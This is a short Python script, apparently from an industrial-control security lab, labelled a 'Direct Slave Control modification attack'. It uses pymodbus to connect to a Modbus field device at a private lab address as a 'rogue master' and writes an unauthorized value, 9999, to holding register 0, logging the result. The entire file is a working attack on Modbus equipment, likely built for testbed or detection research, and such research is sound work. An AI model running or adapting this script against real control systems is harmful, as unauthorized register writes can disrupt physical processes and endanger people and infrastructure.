"""
Direct Slave Control modification attack.

Sends write requests to the field device directly.
"""
from datetime import datetime

from pymodbus.client import ModbusTcpClient

SERVER_IP = "172.28.0.10"   # modbus-server (field device)
MODBUS_PORT = 502

TARGET_ADDRESS = 0
MALICIOUS_VALUE = 9999


def main():
    client = ModbusTcpClient(SERVER_IP, port=MODBUS_PORT)
    if not client.connect():
        print("Could not connect to field device")
        return

    timestamp = datetime.now().isoformat(timespec="seconds")
    print(f"[{timestamp}] Connected directly to {SERVER_IP}:{MODBUS_PORT} as a rogue master")

    rq = client.write_register(TARGET_ADDRESS, MALICIOUS_VALUE)
    timestamp = datetime.now().isoformat(timespec="seconds")
    if rq.isError():
        print(f"[{timestamp}] Write failed: {rq}")
    else:
        print(f"[{timestamp}] Wrote holding register {TARGET_ADDRESS} = {MALICIOUS_VALUE} (unauthorized)")

    client.close()


if __name__ == "__main__":
    main()
